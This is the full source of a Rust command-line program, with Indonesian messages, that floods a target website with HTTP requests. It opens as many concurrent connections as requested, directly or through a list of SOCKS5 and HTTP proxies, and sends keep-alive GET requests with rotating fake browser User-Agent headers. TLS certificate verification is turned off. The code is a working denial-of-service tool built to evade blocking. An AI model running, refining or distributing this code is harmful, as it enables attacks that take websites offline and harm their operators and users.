use std::io::{self, BufRead, BufReader};
use std::net::{IpAddr, SocketAddr};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::sync::Semaphore;
use tokio::task::JoinSet;
use tokio::time::sleep;

use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::pki_types::{CertificateDer, ServerName, UnixTime};
use rustls::{ClientConfig, DigitallySignedStruct, Error as TlsError, SignatureScheme};
use tokio_rustls::TlsConnector;

const READ_CAP: usize = 8192;
const BODY_CAP: usize = 1_000_000;
const HDR_CAP: usize = 65536;
const CONNECT_TIMEOUT: Duration = Duration::from_secs(5);
const DEFAULT_MAX_CONCURRENCY: usize = 1024;

struct Stats {
    sent: AtomicU64,
    recv: AtomicU64,
    errors: AtomicU64,
}

impl Stats {
    fn new() -> Self {
        Self {
            sent: AtomicU64::new(0),
            recv: AtomicU64::new(0),
            errors: AtomicU64::new(0),
        }
    }
}

trait IoStream: AsyncRead + AsyncWrite + Unpin + Send {}
impl<T: AsyncRead + AsyncWrite + Unpin + Send> IoStream for T {}
type Stream = Box<dyn IoStream>;

#[derive(Debug)]
struct NoVerify;

impl ServerCertVerifier for NoVerify {
    fn verify_server_cert(
        &self,
        _end_entity: &CertificateDer<'_>,
        _intermediates: &[CertificateDer<'_>],
        _server_name: &ServerName<'_>,
        _ocsp_response: &[u8],
        _now: UnixTime,
    ) -> Result<ServerCertVerified, TlsError> {
        Ok(ServerCertVerified::assertion())
    }

    fn verify_tls12_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, TlsError> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn verify_tls13_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, TlsError> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        vec![
            SignatureScheme::RSA_PKCS1_SHA256,
            SignatureScheme::RSA_PKCS1_SHA384,
            SignatureScheme::RSA_PKCS1_SHA512,
            SignatureScheme::ECDSA_NISTP256_SHA256,
            SignatureScheme::ECDSA_NISTP384_SHA384,
            SignatureScheme::ECDSA_NISTP521_SHA512,
            SignatureScheme::RSA_PSS_SHA256,
            SignatureScheme::RSA_PSS_SHA384,
            SignatureScheme::RSA_PSS_SHA512,
            SignatureScheme::ED25519,
        ]
    }
}

struct Target {
    host: String,
    port: u16,
    tls: bool,
    server_name: ServerName<'static>,
    connector: Option<TlsConnector>,
    requests: Vec<Vec<u8>>,
}

#[derive(Clone, Copy)]
enum ProxyKind {
    Socks5,
    Http,
}

struct Proxy {
    host: String,
    port: u16,
    auth: Option<(String, String)>,
    kind: ProxyKind,
}

struct Rng(u64);

impl Rng {
    fn new(seed: u64) -> Self {
        let s = seed ^ 0x9E37_79B9_7F4A_7C15;
        Rng(if s == 0 { 0x2545_F491_4F6C_DD1D } else { s })
    }
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    fn below(&mut self, n: usize) -> usize {
        if n == 0 {
            0
        } else {
            (self.next() % n as u64) as usize
        }
    }
}

#[tokio::main]
async fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        print_usage();
        std::process::exit(1);
    }

    let host = args[1].clone();
    let duration: f64 = match args[2].parse::<f64>() {
        Ok(v) if v.is_finite() && v > 0.0 => v,
        _ => {
            eprintln!("durasi tidak valid: {}", args[2]);
            std::process::exit(1);
        }
    };

    let mut status = false;
    let mut mode_arg: Option<String> = None;
    for a in &args[3..] {
        if a == "--status" || a == "-s" {
            status = true;
        } else if mode_arg.is_none() {
            mode_arg = Some(a.clone());
        }
    }

    let _ = rustls::crypto::ring::default_provider().install_default();

    let target = match parse_target(&host) {
        Ok(t) => Arc::new(t),
        Err(e) => {
            eprintln!("target tidak valid: {e}");
            std::process::exit(1);
        }
    };

    let stats = Arc::new(Stats::new());
    if status {
        let s = stats.clone();
        tokio::spawn(async move { status_loop(s).await });
    }

    let deadline = Instant::now() + Duration::from_secs_f64(duration);

    let mode_arg = match mode_arg {
        Some(m) => m,
        None => {
            eprintln!("argumen mode (worker atau file proxy) wajib");
            std::process::exit(1);
        }
    };

    if !mode_arg.is_empty() && mode_arg.bytes().all(|b| b.is_ascii_digit()) {
        let workers: usize = match mode_arg.parse() {
            Ok(v) if v > 0 => v,
            _ => {
                eprintln!("worker tidak valid: {mode_arg}");
                std::process::exit(1);
            }
        };
        run_direct_mode(target.clone(), workers, deadline, stats.clone()).await;
    } else {
        run_proxy_mode(target.clone(), &mode_arg, deadline, stats.clone()).await;
    }

    print_final(&stats);
}

async fn status_loop(stats: Arc<Stats>) {
    let mut last_sent = 0u64;
    let mut last_recv = 0u64;
    loop {
        sleep(Duration::from_secs(1)).await;
        let sent = stats.sent.load(Ordering::Relaxed);
        let recv = stats.recv.load(Ordering::Relaxed);
        let errs = stats.errors.load(Ordering::Relaxed);
        let ds = sent.saturating_sub(last_sent);
        let dr = recv.saturating_sub(last_recv);
        last_sent = sent;
        last_recv = recv;
        eprintln!("[status] terkirim={sent} (+{ds}/s) diterima={recv}B (+{dr}B/s) error={errs}");
    }
}

fn print_final(stats: &Stats) {
    let sent = stats.sent.load(Ordering::Relaxed);
    let recv = stats.recv.load(Ordering::Relaxed);
    let errs = stats.errors.load(Ordering::Relaxed);
    eprintln!("selesai: terkirim={sent} diterima={recv}B error={errs}");
}

async fn run_direct_mode(target: Arc<Target>, workers: usize, deadline: Instant, stats: Arc<Stats>) {
    let ips = match resolve_target(&target.host, target.port).await {
        Ok(v) => Arc::new(v),
        Err(e) => {
            eprintln!("gagal resolve DNS '{}': {e}", target.host);
            return;
        }
    };
    let mut set = JoinSet::new();
    let base = now_seed();
    for i in 0..workers {
        let t = target.clone();
        let ips2 = ips.clone();
        let s = stats.clone();
        let seed = base.wrapping_add((i as u64).wrapping_mul(0x9E37_79B9_7F4A_7C15));
        set.spawn(async move {
            run_direct_worker(t, ips2, deadline, s, seed).await;
        });
    }
    tokio::time::sleep_until(tokio::time::Instant::from_std(deadline)).await;
    set.abort_all();
    while set.join_next().await.is_some() {}
}

async fn run_direct_worker(
    target: Arc<Target>,
    ips: Arc<Vec<IpAddr>>,
    deadline: Instant,
    stats: Arc<Stats>,
    seed: u64,
) {
    let mut rng = Rng::new(seed);
    let mut read_buf = vec![0u8; READ_CAP];
    let mut header_buf = Vec::with_capacity(1024);
    while Instant::now() < deadline {
        let ip = ips[rng.below(ips.len())];
        let addr = SocketAddr::new(ip, target.port);
        let tcp = match tokio::time::timeout(CONNECT_TIMEOUT, TcpStream::connect(addr)).await {
            Ok(Ok(s)) => s,
            _ => {
                stats.errors.fetch_add(1, Ordering::Relaxed);
                sleep(Duration::from_millis(50)).await;
                continue;
            }
        };
        let mut stream = match maybe_tls(tcp, target.as_ref()).await {
            Ok(s) => s,
            Err(_) => {
                stats.errors.fetch_add(1, Ordering::Relaxed);
                sleep(Duration::from_millis(50)).await;
                continue;
            }
        };
        flood_conn(
            &mut stream,
            target.as_ref(),
            &mut rng,
            &mut read_buf,
            &mut header_buf,
            deadline,
            &stats,
        )
        .await;
    }
}

async fn run_proxy_mode(target: Arc<Target>, path: &str, deadline: Instant, stats: Arc<Stats>) {
    let max_conc = env_usize("MAX_CONCURRENCY", DEFAULT_MAX_CONCURRENCY);
    let sem = Arc::new(Semaphore::new(max_conc));
    let file = match std::fs::File::open(path) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("gagal membuka file proxy '{path}': {e}");
            return;
        }
    };
    let reader = BufReader::new(file);
    let mut set = JoinSet::new();
    let base = now_seed();
    let mut idx: u64 = 0;

    for line in reader.lines() {
        let line = match line {
            Ok(l) => l,
            Err(_) => continue,
        };
        let p = line.trim();
        if p.is_empty() || p.starts_with('#') {
            continue;
        }
        if Instant::now() >= deadline {
            break;
        }
        let proxy = match parse_proxy(p) {
            Ok(x) => x,
            Err(_) => continue,
        };
        let target2 = target.clone();
        let stats2 = stats.clone();
        let sem2 = sem.clone();
        let seed = base.wrapping_add(idx.wrapping_mul(0x9E37_79B9_7F4A_7C15));
        idx += 1;
        set.spawn(async move {
            let _permit = match sem2.acquire_owned().await {
                Ok(p) => p,
                Err(_) => return,
            };
            run_proxy_worker(&proxy, target2.as_ref(), deadline, &stats2, seed).await;
        });
    }

    tokio::time::sleep_until(tokio::time::Instant::from_std(deadline)).await;
    set.abort_all();
    while set.join_next().await.is_some() {}
}

async fn run_proxy_worker(
    proxy: &Proxy,
    target: &Target,
    deadline: Instant,
    stats: &Stats,
    seed: u64,
) {
    let mut rng = Rng::new(seed);
    let mut read_buf = vec![0u8; READ_CAP];
    let mut header_buf = Vec::with_capacity(1024);
    while Instant::now() < deadline {
        let tcp = match tokio::time::timeout(CONNECT_TIMEOUT, connect_via_proxy(proxy, target)).await
        {
            Ok(Ok(s)) => s,
            _ => {
                stats.errors.fetch_add(1, Ordering::Relaxed);
                return;
            }
        };
        let mut stream = match maybe_tls(tcp, target).await {
            Ok(s) => s,
            Err(_) => {
                stats.errors.fetch_add(1, Ordering::Relaxed);
                return;
            }
        };
        flood_conn(
            &mut stream,
            target,
            &mut rng,
            &mut read_buf,
            &mut header_buf,
            deadline,
            stats,
        )
        .await;
    }
}

async fn flood_conn(
    stream: &mut Stream,
    target: &Target,
    rng: &mut Rng,
    read_buf: &mut [u8],
    header_buf: &mut Vec<u8>,
    deadline: Instant,
    stats: &Stats,
) {
    loop {
        if Instant::now() >= deadline {
            return;
        }
        let req = &target.requests[rng.below(target.requests.len())];
        if stream.write_all(req).await.is_err() {
            stats.errors.fetch_add(1, Ordering::Relaxed);
            return;
        }
        stats.sent.fetch_add(1, Ordering::Relaxed);
        match read_response(stream.as_mut(), read_buf, header_buf, stats).await {
            Ok(true) => {}
            Ok(false) => return,
            Err(_) => {
                stats.errors.fetch_add(1, Ordering::Relaxed);
                return;
            }
        }
    }
}

async fn read_response(
    stream: &mut dyn IoStream,
    read_buf: &mut [u8],
    header_buf: &mut Vec<u8>,
    stats: &Stats,
) -> io::Result<bool> {
    header_buf.clear();
    loop {
        let n = stream.read(read_buf).await?;
        if n == 0 {
            return Ok(false);
        }
        stats.recv.fetch_add(n as u64, Ordering::Relaxed);
        header_buf.extend_from_slice(&read_buf[..n]);

        if let Some(pos) = find_subseq(header_buf, b"\r\n\r\n") {
            let head_end = pos + 4;
            let head = &header_buf[..pos];
            let body_already = header_buf.len() - head_end;

            let chunked = header_value(head, b"transfer-encoding")
                .map(|v| v.windows(7).any(|w| w.eq_ignore_ascii_case(b"chunked")))
                .unwrap_or(false);
            let conn_close = header_value(head, b"connection")
                .map(|v| v.windows(5).any(|w| w.eq_ignore_ascii_case(b"close")))
                .unwrap_or(false);

            if chunked || conn_close {
                return Ok(false);
            }

            if let Some(cl) = header_value(head, b"content-length")
                .and_then(|v| std::str::from_utf8(v).ok())
                .and_then(|s| s.trim().parse::<usize>().ok())
            {
                if cl > BODY_CAP {
                    return Ok(false);
                }
                let mut remaining = cl.saturating_sub(body_already);
                while remaining > 0 {
                    let n = stream.read(read_buf).await?;
                    if n == 0 {
                        return Ok(false);
                    }
                    stats.recv.fetch_add(n as u64, Ordering::Relaxed);
                    remaining = remaining.saturating_sub(n);
                }
                return Ok(true);
            }
            return Ok(false);
        }

        if header_buf.len() > HDR_CAP {
            return Ok(false);
        }
    }
}

async fn maybe_tls(tcp: TcpStream, target: &Target) -> io::Result<Stream> {
    if !target.tls {
        let s: Stream = Box::new(tcp);
        return Ok(s);
    }
    let connector = target
        .connector
        .as_ref()
        .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "tls belum siap"))?;
    let tls = connector
        .connect(target.server_name.clone(), tcp)
        .await
        .map_err(|e| io::Error::new(io::ErrorKind::Other, format!("tls: {e}")))?;
    let s: Stream = Box::new(tls);
    Ok(s)
}

async fn connect_via_proxy(proxy: &Proxy, target: &Target) -> io::Result<TcpStream> {
    match proxy.kind {
        ProxyKind::Socks5 => socks5_connect(proxy, &target.host, target.port).await,
        ProxyKind::Http => http_proxy_connect(proxy, &target.host, target.port).await,
    }
}

async fn socks5_connect(
    proxy: &Proxy,
    target_host: &str,
    target_port: u16,
) -> io::Result<TcpStream> {
    let mut stream = TcpStream::connect((proxy.host.as_str(), proxy.port)).await?;

    let mut greeting = Vec::with_capacity(4);
    greeting.push(0x05);
    if proxy.auth.is_some() {
        greeting.push(0x02);
        greeting.push(0x00);
        greeting.push(0x02);
    } else {
        greeting.push(0x01);
        greeting.push(0x00);
    }
    stream.write_all(&greeting).await?;

    let mut resp = [0u8; 2];
    stream.read_exact(&mut resp).await?;
    if resp[0] != 0x05 {
        return Err(io::Error::new(io::ErrorKind::Other, "socks5: versi tidak cocok"));
    }

    match resp[1] {
        0x00 => {}
        0x02 => {
            let (u, p) = proxy
                .auth
                .as_ref()
                .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "socks5: butuh auth"))?;
            if u.len() > 255 || p.len() > 255 {
                return Err(io::Error::new(
                    io::ErrorKind::Other,
                    "socks5: kredensial terlalu panjang",
                ));
            }
            let mut auth = Vec::with_capacity(3 + u.len() + p.len());
            auth.push(0x01);
            auth.push(u.len() as u8);
            auth.extend_from_slice(u.as_bytes());
            auth.push(p.len() as u8);
            auth.extend_from_slice(p.as_bytes());
            stream.write_all(&auth).await?;

            let mut ar = [0u8; 2];
            stream.read_exact(&mut ar).await?;
            if ar[1] != 0x00 {
                return Err(io::Error::new(io::ErrorKind::Other, "socks5: auth gagal"));
            }
        }
        _ => {
            return Err(io::Error::new(
                io::ErrorKind::Other,
                "socks5: metode auth ditolak",
            ))
        }
    }

    let hb = target_host.as_bytes();
    if hb.len() > 255 {
        return Err(io::Error::new(
            io::ErrorKind::Other,
            "socks5: host terlalu panjang",
        ));
    }
    let mut req = Vec::with_capacity(7 + hb.len());
    req.push(0x05);
    req.push(0x01);
    req.push(0x00);
    req.push(0x03);
    req.push(hb.len() as u8);
    req.extend_from_slice(hb);
    req.push((target_port >> 8) as u8);
    req.push((target_port & 0xff) as u8);
    stream.write_all(&req).await?;

    let mut head = [0u8; 4];
    stream.read_exact(&mut head).await?;
    if head[0] != 0x05 || head[1] != 0x00 {
        return Err(io::Error::new(
            io::ErrorKind::Other,
            format!("socks5: connect gagal (rep={})", head[1]),
        ));
    }

    match head[3] {
        0x01 => {
            let mut a = [0u8; 4];
            stream.read_exact(&mut a).await?;
        }
        0x04 => {
            let mut a = [0u8; 16];
            stream.read_exact(&mut a).await?;
        }
        0x03 => {
            let mut l = [0u8; 1];
            stream.read_exact(&mut l).await?;
            let mut d = vec![0u8; l[0] as usize];
            stream.read_exact(&mut d).await?;
        }
        _ => {
            return Err(io::Error::new(
                io::ErrorKind::Other,
                "socks5: atyp tidak dikenal",
            ))
        }
    }
    let mut p = [0u8; 2];
    stream.read_exact(&mut p).await?;

    Ok(stream)
}

async fn http_proxy_connect(
    proxy: &Proxy,
    target_host: &str,
    target_port: u16,
) -> io::Result<TcpStream> {
    let mut stream = TcpStream::connect((proxy.host.as_str(), proxy.port)).await?;
    let authority = format!("{target_host}:{target_port}");

    let mut req = String::new();
    req.push_str(&format!("CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\n"));
    if let Some((u, p)) = &proxy.auth {
        let cred = b64(format!("{u}:{p}").as_bytes());
        req.push_str(&format!("Proxy-Authorization: Basic {cred}\r\n"));
    }
    req.push_str("\r\n");
    stream.write_all(req.as_bytes()).await?;

    let mut header = Vec::with_capacity(256);
    let mut byte = [0u8; 1];
    loop {
        stream.read_exact(&mut byte).await?;
        header.push(byte[0]);
        if header.ends_with(b"\r\n\r\n") {
            break;
        }
        if header.len() > 16384 {
            return Err(io::Error::new(
                io::ErrorKind::Other,
                "http proxy: header terlalu panjang",
            ));
        }
    }

    if header.len() < 12 || &header[..7] != b"HTTP/1." {
        return Err(io::Error::new(
            io::ErrorKind::Other,
            "http proxy: respons tidak valid",
        ));
    }
    let status = &header[9..12];
    if status != b"200" {
        return Err(io::Error::new(
            io::ErrorKind::Other,
            "http proxy: CONNECT ditolak",
        ));
    }

    Ok(stream)
}

fn b64(input: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((input.len() + 2) / 3 * 4);
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
        let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        if chunk.len() > 1 {
            out.push(TABLE[((n >> 6) & 63) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(TABLE[(n & 63) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

fn parse_target(input: &str) -> Result<Target, String> {
    let input = input.trim();
    if input.is_empty() {
        return Err("target kosong".into());
    }
    let (scheme, rest) = match input.split_once("://") {
        Some((s, r)) => (Some(s.to_ascii_lowercase()), r),
        None => (None, input),
    };
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, "/"),
    };

    let default_port = match scheme.as_deref() {
        Some("https") => 443,
        Some("http") | None => 80,
        Some(other) => return Err(format!("skema tidak didukung: {other}")),
    };
    let (host, port, explicit_port) = split_host_port_def(authority, default_port)?;
    if host.is_empty() {
        return Err("host kosong".into());
    }

    let tls = match scheme.as_deref() {
        Some("https") => true,
        Some("http") => false,
        None => explicit_port && port == 443,
        _ => false,
    };

    let host_header = if (tls && port == 443) || (!tls && port == 80) {
        host.clone()
    } else {
        format!("{host}:{port}")
    };

    let server_name: ServerName<'static> = ServerName::try_from(host.clone())
        .or_else(|_| ServerName::try_from("example.com".to_string()))
        .map_err(|_| "server name tidak valid".to_string())?;

    let connector = if tls {
        let mut cfg = ClientConfig::builder()
            .dangerous()
            .with_custom_certificate_verifier(Arc::new(NoVerify))
            .with_no_client_auth();
        cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
        Some(TlsConnector::from(Arc::new(cfg)))
    } else {
        None
    };

    let requests = build_requests(&host_header, path);

    Ok(Target {
        host,
        port,
        tls,
        server_name,
        connector,
        requests,
    })
}

fn build_requests(host_header: &str, path: &str) -> Vec<Vec<u8>> {
    const UAS: &[&str] = &[
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 OPR/109.0.0.0",
    ];
    let mut out = Vec::with_capacity(UAS.len());
    for ua in UAS {
        let mut r = String::with_capacity(512);
        r.push_str("GET ");
        r.push_str(path);
        r.push_str(" HTTP/1.1\r\n");
        r.push_str("Host: ");
        r.push_str(host_header);
        r.push_str("\r\n");
        r.push_str("User-Agent: ");
        r.push_str(ua);
        r.push_str("\r\n");
        r.push_str("Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n");
        r.push_str("Accept-Language: en-US,en;q=0.9\r\n");
        r.push_str("Accept-Encoding: gzip, deflate, br\r\n");
        r.push_str("Connection: keep-alive\r\n");
        r.push_str("Upgrade-Insecure-Requests: 1\r\n");
        r.push_str("Sec-Fetch-Dest: document\r\n");
        r.push_str("Sec-Fetch-Mode: navigate\r\n");
        r.push_str("Sec-Fetch-Site: none\r\n");
        r.push_str("Sec-Fetch-User: ?1\r\n");
        r.push_str("Cache-Control: no-cache\r\n");
        r.push_str("Pragma: no-cache\r\n");
        r.push_str("\r\n");
        out.push(r.into_bytes());
    }
    out
}

fn split_host_port_def(authority: &str, default: u16) -> Result<(String, u16, bool), String> {
    if let Some(rest) = authority.strip_prefix('[') {
        if let Some(end) = rest.find(']') {
            let host = rest[..end].to_string();
            let after = &rest[end + 1..];
            if let Some(p) = after.strip_prefix(':') {
                let port = p
                    .parse::<u16>()
                    .map_err(|_| "port tidak valid".to_string())?;
                return Ok((host, port, true));
            }
            return Ok((host, default, false));
        }
    }
    match authority.rsplit_once(':') {
        Some((h, p))
            if !h.is_empty() && !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()) =>
        {
            let port = p
                .parse::<u16>()
                .map_err(|_| "port tidak valid".to_string())?;
            Ok((h.to_string(), port, true))
        }
        _ => Ok((authority.to_string(), default, false)),
    }
}

fn split_host_port_str(s: &str) -> Result<(String, u16), String> {
    if let Some(rest) = s.strip_prefix('[') {
        if let Some(end) = rest.find(']') {
            let host = rest[..end].to_string();
            let after = &rest[end + 1..];
            let port = match after.strip_prefix(':') {
                Some(p) => p
                    .parse::<u16>()
                    .map_err(|_| "port proxy tidak valid".to_string())?,
                None => return Err("proxy tanpa port".into()),
            };
            return Ok((host, port));
        }
    }
    match s.rsplit_once(':') {
        Some((h, p))
            if !h.is_empty() && !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()) =>
        {
            let port = p
                .parse::<u16>()
                .map_err(|_| "port proxy tidak valid".to_string())?;
            Ok((h.to_string(), port))
        }
        _ => Err("format proxy harus host:port".into()),
    }
}

fn parse_proxy(raw: &str) -> Result<Proxy, String> {
    let s = raw.trim();
    if s.is_empty() {
        return Err("kosong".into());
    }
    let (scheme, rest) = match s.split_once("://") {
        Some((sch, r)) => (Some(sch.to_ascii_lowercase()), r),
        None => (None, s),
    };
    let kind = match scheme.as_deref() {
        Some("socks5") | Some("socks5h") | None => ProxyKind::Socks5,
        Some("http") | Some("https") => ProxyKind::Http,
        Some(other) => return Err(format!("skema proxy tidak didukung: {other}")),
    };

    let (auth, hostport) = match rest.rsplit_once('@') {
        Some((ui, hp)) => {
            let (u, p) = match ui.split_once(':') {
                Some((u, p)) => (u.to_string(), p.to_string()),
                None => (ui.to_string(), String::new()),
            };
            (Some((u, p)), hp)
        }
        None => (None, rest),
    };

    let (host, port) = split_host_port_str(hostport)?;
    Ok(Proxy {
        host,
        port,
        auth,
        kind,
    })
}

async fn resolve_target(host: &str, port: u16) -> io::Result<Vec<IpAddr>> {
    let addrs = tokio::net::lookup_host((host, port)).await?;
    let ips: Vec<IpAddr> = addrs.map(|s| s.ip()).collect();
    if ips.is_empty() {
        Err(io::Error::new(io::ErrorKind::Other, "DNS kosong"))
    } else {
        Ok(ips)
    }
}

fn find_subseq(hay: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || hay.len() < needle.len() {
        return None;
    }
    hay.windows(needle.len()).position(|w| w == needle)
}

fn trim_ascii(s: &[u8]) -> &[u8] {
    let mut start = 0usize;
    let mut end = s.len();
    while start < end && (s[start] == b' ' || s[start] == b'\t') {
        start += 1;
    }
    while end > start && (s[end - 1] == b' ' || s[end - 1] == b'\t' || s[end - 1] == b'\r') {
        end -= 1;
    }
    &s[start..end]
}

fn header_value<'a>(head: &'a [u8], name: &[u8]) -> Option<&'a [u8]> {
    for line in head.split(|&b| b == b'\n') {
        let line = if line.ends_with(b"\r") {
            &line[..line.len() - 1]
        } else {
            line
        };
        if let Some(colon) = line.iter().position(|&b| b == b':') {
            let (k, v) = (&line[..colon], &line[colon + 1..]);
            if k.eq_ignore_ascii_case(name) {
                return Some(trim_ascii(v));
            }
        }
    }
    None
}

fn env_usize(name: &str, default: usize) -> usize {
    std::env::var(name)
        .ok()
        .and_then(|v| v.trim().parse::<usize>().ok())
        .filter(|&v| v > 0)
        .unwrap_or(default)
}

fn now_seed() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0x1234_5678_9abc_def0)
}

fn print_usage() {
    eprintln!("Pemakaian:");
    eprintln!("  rust <host[:port]|url> <detik> <worker> [--status]        # direct");
    eprintln!("  rust <host[:port]|url> <detik> <file_proxy> [--status]    # via proxy");
    eprintln!();
    eprintln!("Contoh:");
    eprintln!("  rust example.com:80 10 500 --status");
    eprintln!("  rust https://example.com/ 10 300 --status");
    eprintln!("  rust example.com 30 proxi.txt --status");
    eprintln!();
    eprintln!("Catatan:");
    eprintln!("  - https otomatis pakai TLS (verifikasi sertifikat DIMATIKAN).");
    eprintln!("  - Proxy didukung: socks5://, socks5h://, http://, atau ip:port (socks5).");
    eprintln!("  - Batas koneksi paralel via env MAX_CONCURRENCY (default {DEFAULT_MAX_CONCURRENCY}).");
}
